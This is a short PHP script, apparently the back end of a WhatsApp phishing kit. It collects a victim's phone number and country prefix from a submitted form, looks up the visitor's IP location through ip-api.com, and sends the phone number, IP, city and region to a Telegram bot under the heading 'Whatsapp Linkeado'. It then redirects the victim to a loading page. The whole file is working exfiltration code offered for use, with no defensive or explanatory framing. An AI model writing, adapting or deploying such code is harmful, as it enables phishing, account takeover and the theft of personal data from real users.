<?php
// Configuración del bot
include 'tlg.php'; // define $token y $chat_id

// Función para obtener IP real
function obtenerIPreal() {
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        return $_SERVER['HTTP_CF_CONNECTING_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    } elseif (!empty($_SERVER['REMOTE_ADDR'])) {
        return $_SERVER['REMOTE_ADDR'];
    }
    return '0.0.0.0';
}

$ip = obtenerIPreal();

// Obtener detalles de IP vía cURL
$curl_ip = curl_init("http://ip-api.com/json/$ip");
curl_setopt($curl_ip, CURLOPT_RETURNTRANSFER, true);
curl_setopt($curl_ip, CURLOPT_TIMEOUT, 10);
$response_ip = curl_exec($curl_ip);
curl_close($curl_ip);

$detalles = json_decode($response_ip, true);
$pais = $detalles["country"] ?? 'No detectado';
$ciudad = $detalles["city"] ?? 'No detectada';
$region = $detalles["regionName"] ?? 'No detectada';

$telefono = $_POST['telefono'] ?? 'No enviado';
$prefijo = $_POST['pais'] ?? '';

$mensaje  = "📱 <b>Whatsapp Linkeado</b>\n";
$mensaje .= "🌍 País: <b>$prefijo</b>\n";
$mensaje .= "📞 Teléfono: <code>$telefono</code>\n\n";
$mensaje .= "🌐 IP: <code>$ip</code>\n";
$mensaje .= "📍 Ciudad: <b>$ciudad</b>\n";
$mensaje .= "🗺️ Región: <b>$region</b>\n";
$mensaje .= "🌎 País IP: <b>$pais</b>";

// ✅ CORREGIDO: Eliminado el espacio extra
$telegram_url = "https://api.telegram.org/bot$token/sendMessage";
$datos = [
    'chat_id' => $chat_id,
    'text' => $mensaje,
    'parse_mode' => 'HTML'
];

$ch = curl_init($telegram_url);
curl_setopt_array($ch, [
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => $datos,
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT => 10
]);

$resultado = curl_exec($ch);

if (curl_errno($ch)) {
    error_log("Curl Telegram error: " . curl_error($ch));
}
curl_close($ch);

// Limpiar buffer y redirigir
if (ob_get_level()) {
    ob_end_clean();
}
header("Location: cargando.php");
exit;
?>